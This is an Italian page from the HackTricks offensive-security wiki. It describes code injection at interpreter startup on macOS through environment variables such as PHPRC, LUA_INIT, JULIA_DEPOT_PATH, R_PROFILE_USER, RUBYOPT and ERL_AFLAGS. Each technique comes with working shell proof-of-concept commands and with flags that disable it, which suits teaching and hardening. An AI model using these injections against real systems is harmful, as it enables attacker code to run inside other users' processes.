# <span class="translation-source-anchor" id="macos-interpreter-startup-injection-via-environment-variables"></span>Iniezione all’avvio dell’interprete macOS tramite variabili d’ambiente

{{#include ../../../banners/hacktricks-training.md}}

Queste tecniche specifiche per runtime usano variabili d’ambiente ereditate per selezionare la configurazione di avvio, precaricare codice o fornire flag alla VM prima del carico di lavoro previsto. Alcune varianti si basano su file; Lua ed Erlang supportano anche l’esecuzione di codice inline.

## <span class="translation-source-anchor" id="php-startup-configuration"></span>Configurazione di avvio PHP

### <span class="translation-source-anchor" id="phprc--php_ini_scan_dir-and-auto_prepend_file"></span>`PHPRC` / `PHP_INI_SCAN_DIR` e `auto_prepend_file`

PHP CLI e CGI leggono la configurazione a ogni invocazione. `PHPRC` può selezionare un file `php.ini` leggibile dall’attaccante, mentre `PHP_INI_SCAN_DIR` può reindirizzare la directory in cui vengono cercati altri file `.ini`. La direttiva `auto_prepend_file` fa sì che PHP analizzi un file prima dello script richiesto, perciò questa combinazione consente l’esecuzione di codice all’avvio.<sup>[[1]](#references)[[2]](#references)</sup>

```bash
cat >/tmp/php-payload.php <<'PHP'
<?php file_put_contents('/tmp/php-prepend-executed', 'ok'); ?>
PHP
echo 'auto_prepend_file=/tmp/php-payload.php' >/tmp/attacker-php.ini

PHPRC=/tmp/attacker-php.ini php victim.php
```

Un’alternativa consiste nell’usare una directory contenente un file `.ini`:

```bash
mkdir -p /tmp/php-conf.d
echo 'auto_prepend_file=/tmp/php-payload.php' >/tmp/php-conf.d/99-prepend.ini
PHP_INI_SCAN_DIR=/tmp/php-conf.d php victim.php
```

L’opzione `-n` ignora `php.ini`; un percorso esplicito e attendibile specificato con `-c` ha la precedenza su `PHPRC`. Ricorda che un server SAPI a esecuzione prolungata normalmente legge la configurazione all’avvio del server web, mentre CLI e CGI lo fanno a ogni invocazione.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="lua-startup-code"></span>Codice di avvio Lua

### `LUA_INIT`

Prima di elaborare le opzioni della riga di comando o lo script di destinazione, l’interprete Lua autonomo esegue `LUA_INIT_<major>_<minor>` oppure, se la variabile con versione specifica non è impostata, `LUA_INIT`. Un valore che inizia con `@` indica un file; qualsiasi altro valore viene valutato direttamente come codice Lua. Ciò consente l’esecuzione all’avvio sia da file sia senza file.<sup>[[3]](#references)</sup>

```bash
# File-backed
echo 'os.execute("touch /tmp/lua-init-executed")' >/tmp/lua-init.lua
LUA_INIT_5_4=@/tmp/lua-init.lua lua victim.lua

# Fileless
LUA_INIT='os.execute("touch /tmp/lua-inline-executed")' lua victim.lua
```

Il nome esatto della variabile con versione specifica varia a seconda dell’interprete, ad esempio `LUA_INIT_5_4`. `lua -E` ignora tutte le variabili d’ambiente, incluse quelle per il codice di avvio e i percorsi dei moduli Lua.

## <span class="translation-source-anchor" id="julia-startup-depot"></span>Depot di avvio Julia

### <span class="translation-source-anchor" id="julia_depot_path-and-startupjl"></span>`JULIA_DEPOT_PATH` e `startup.jl`

Di norma, all’avvio Julia esegue `config/startup.jl` dal primo depot. `JULIA_DEPOT_PATH` controlla l’elenco dei depot, quindi impostarlo su un albero leggibile dall’attaccante reindirizza il file di avvio caricato automaticamente.<sup>[[4]](#references)[[5]](#references)</sup>

```bash
mkdir -p /tmp/julia-depot/config
echo 'run(`touch /tmp/julia-startup-executed`)' >/tmp/julia-depot/config/startup.jl

# A trailing empty entry expands to Julia's default depots.
JULIA_DEPOT_PATH=/tmp/julia-depot: julia victim.jl
```

Il separatore finale è utile se la vittima ha ancora bisogno dei suoi normali pacchetti. `julia --startup-file=no` disabilita questo file di avvio. Cancella la variabile prima del lancio, poiché controlla anche i registri dei pacchetti, gli ambienti, le cache e i percorsi di caricamento del codice.

## <span class="translation-source-anchor" id="gnu-octave-startup-files"></span>File di avvio di GNU Octave

### `OCTAVE_SITE_INITFILE` / `OCTAVE_VERSION_INITFILE`

Durante l’avvio GNU Octave esegue diversi file contenenti comandi Octave validi. `OCTAVE_SITE_INITFILE` sostituisce il file di avvio globale e `OCTAVE_VERSION_INITFILE` sostituisce quello specifico della versione, consentendo a entrambe le variabili di reindirizzare l’esecuzione automatica verso un file leggibile dall’attaccante.<sup>[[6]](#references)</sup>

```bash
cat >/tmp/octave-startup.m <<'OCTAVE'
system('touch /tmp/octave-startup-executed');
OCTAVE

OCTAVE_SITE_INITFILE=/tmp/octave-startup.m octave-cli --quiet victim.m
```

`--no-init-file` ignora solo i file utente, come `~/.octaverc`; **non** impedisce la sostituzione del file globale descritta sopra. Usa `--no-site-file` per i file globali oppure `--norc` / `-f` per disabilitare tutti i file di avvio.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="r-startup-profiles-and-package-loading"></span>Profili di avvio e caricamento dei pacchetti in R

### `R_PROFILE_USER` / `R_PROFILE`

All’avvio, R esegue i file di profilo globali e utente contenenti codice R. `R_PROFILE` seleziona il profilo globale e `R_PROFILE_USER` seleziona il profilo utente, consentendo a un ambiente ereditato di reindirizzare una delle due ricerche verso un file leggibile dall’attaccante.<sup>[[8]](#references)</sup>

```bash
echo 'file.create("/tmp/r-profile-executed")' >/tmp/attacker.Rprofile
R_PROFILE_USER=/tmp/attacker.Rprofile Rscript victim.R
```

`--no-init-file` ignora il profilo utente, `--no-site-file` ignora il profilo globale e `--vanilla` include entrambe le protezioni. R elabora prima i file d’ambiente selezionati da `R_ENVIRON` e `R_ENVIRON_USER`, ma questi file impostano solo variabili; le variabili di profilo costituiscono il meccanismo diretto per eseguire codice arbitrario.

### <span class="translation-source-anchor" id="r_default_packages--r_script_default_packages-and-library-paths"></span>`R_DEFAULT_PACKAGES` / `R_SCRIPT_DEFAULT_PACKAGES` e percorsi delle librerie

All'avvio, R collega i pacchetti separati da virgole indicati in `R_DEFAULT_PACKAGES`. `Rscript` dà la precedenza a `R_SCRIPT_DEFAULT_PACKAGES`. La combinazione di una delle due variabili con `R_LIBS`, `R_LIBS_USER` o `R_LIBS_SITE` può fare in modo che R trovi e carichi un pacchetto installato controllato da un utente malintenzionato; il relativo hook `.onLoad` o `.onAttach` viene eseguito automaticamente.<sup>[[8]](#references)[[9]](#references)</sup>

```bash
# Assume an installed package named htpayload exists below /tmp/r-library.
R_LIBS_USER=/tmp/r-library \
R_DEFAULT_PACKAGES=htpayload \
R --no-save --no-restore --silent

R_LIBS_USER=/tmp/r-library \
R_SCRIPT_DEFAULT_PACKAGES=htpayload \
Rscript victim.R
```

È necessario un pacchetto R installato e strutturalmente valido, non basta un semplice file `.R`. `--vanilla` non cancella le variabili ereditate direttamente, quindi un wrapper attendibile deve annullare o sostituire le variabili dei pacchetti predefiniti e dei percorsi delle librerie, oltre a disabilitare i file di profilo.

## <span class="translation-source-anchor" id="ruby-loader-options"></span>Opzioni del caricatore Ruby

### RUBYOPT

Prima di eseguire uno script, Ruby analizza le opzioni della riga di comando supportate dalla variabile d'ambiente `RUBYOPT`. Ruby rifiuta l'esecuzione di codice tramite `-e` in `RUBYOPT`, ma `-I` può anteporre una directory di ricerca delle librerie e `-r` può richiedere una libreria. Pertanto, è possibile fare in modo che un processo che avvia Ruby con variabili d'ambiente controllate da un utente malintenzionato carichi codice Ruby controllato da quest'ultimo.<sup>[[10]](#references)</sup>

Crea `/tmp/inject.rb`:

```ruby:inject.rb
puts `whoami`
```

Crea uno script Ruby innocuo, ad esempio `hello.rb`:

```ruby:hello.rb
puts 'Hello, World!'
```

Eseguilo con un valore controllato di `RUBYOPT`:

```bash
RUBYOPT="-I/tmp -rinject" ruby hello.rb
```

Per disabilitare questo comportamento, passa `--disable=rubyopt` (o `--disable-rubyopt`) **prima** del nome dello script:<sup>[[10]](#references)</sup>

```bash
RUBYOPT="-I/tmp -rinject" ruby --disable=rubyopt hello.rb
```

Un'opzione inserita dopo `hello.rb` viene passata allo script in `ARGV`; non disabilita l'elaborazione precedente di `RUBYOPT` da parte di Ruby.<sup>[[10]](#references)</sup>

```bash
# This still loads /tmp/inject.rb because --disable-rubyopt is an argument to hello.rb.
RUBYOPT="-I/tmp -rinject" ruby hello.rb --disable-rubyopt
```

### RUBYLIB

Invece di anteporre la directory di caricamento con `-I` all'interno di `RUBYOPT`, la variabile d'ambiente separata `RUBYLIB` aggiunge directory al `$LOAD_PATH` di Ruby. In combinazione con `RUBYOPT=-r<module>` carica codice controllato da un utente malintenzionato senza bisogno di `-I` in `RUBYOPT`:<sup>[[10]](#references)</sup>

```bash
echo "puts \`whoami\`" > /tmp/inject.rb
RUBYLIB=/tmp RUBYOPT=-rinject ruby hello.rb
```

## <span class="translation-source-anchor" id="erlang-and-elixir-vm-flags"></span>Flag della VM di Erlang ed Elixir

### <span class="translation-source-anchor" id="erl_aflags-erl_flags-and-erl_zflags"></span>`ERL_AFLAGS`, `ERL_FLAGS` e `ERL_ZFLAGS`

Il launcher `erl` aggiunge `ERL_AFLAGS` all'inizio della riga di comando e `ERL_FLAGS` / `ERL_ZFLAGS` alla fine. Poiché `-eval` valuta un'espressione Erlang durante l'inizializzazione della VM, queste variabili possono consentire l'esecuzione di codice senza file prima del carico di lavoro previsto.<sup>[[11]](#references)</sup>

```bash
ERL_AFLAGS="-noshell -eval 'file:write_file(\"/tmp/erl-aflags-executed\", <<\"ok\">>).' -s init stop" erl
```

Elixir, Mix, Phoenix e molte release di Elixir avviano infine la VM Erlang e possono ereditare questi flag. Verifica il wrapper specifico della release: potrebbe ricostruire o sanificare gli argomenti della VM, mentre alcuni strumenti supportano esplicitamente `ERL_AFLAGS`, `ERL_ZFLAGS` o `ELIXIR_ERL_OPTIONS`.<sup>[[12]](#references)</sup>

A differenza della maggior parte delle tecniche basate su file, il payload `-eval` non richiede alcun file controllato da un utente malintenzionato. Prima di avviare il runtime, un wrapper attendibile dovrebbe cancellare tutte e tre le variabili dei flag Erlang (e `ELIXIR_ERL_OPTIONS` per Elixir); non cercare di consentire singoli flag della VM, a meno che il parser e l'ordine non siano stati compresi appieno.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [File di configurazione PHP](https://www.php.net/manual/en/configuration.file.php)
- [2] [PHP `auto_prepend_file`](https://www.php.net/manual/en/ini.core.php#ini.auto-prepend-file)
- [3] [Interprete standalone Lua 5.4](https://www.lua.org/manual/5.4/manual.html#7)
- [4] [Interfaccia a riga di comando di Julia: file di avvio](https://docs.julialang.org/en/v1/manual/command-line-interface/#Startup-file)
- [5] [Variabili d'ambiente di Julia: `JULIA_DEPOT_PATH`](https://docs.julialang.org/en/v1/manual/environment-variables/#JULIA_DEPOT_PATH)
- [6] [File di avvio di GNU Octave](https://docs.octave.org/latest/Startup-Files.html)
- [7] [Opzioni della riga di comando di GNU Octave](https://docs.octave.org/latest/Command-Line-Options.html)
- [8] [Inizializzazione all'avvio di una sessione R](https://stat.ethz.ch/R-manual/R-devel/library/base/html/Startup.html)
- [9] [Installazione e amministrazione di R: pacchetti aggiuntivi](https://stat.ethz.ch/CRAN/doc/manuals/r-release/R-admin.html)
- [10] [Documentazione di Ruby - Opzioni della riga di comando di Ruby](https://ruby-doc.org/3.4/ruby/options_md.html)
- [11] [Comando `erl` e variabili d'ambiente](https://www.erlang.org/doc/apps/erts/erl_cmd.html)
- [12] [Release di Elixir e opzioni d'ambiente della VM](https://hexdocs.pm/elixir/releases.html#operating-system-scripts)

{{#include ../../../banners/hacktricks-training.md}}
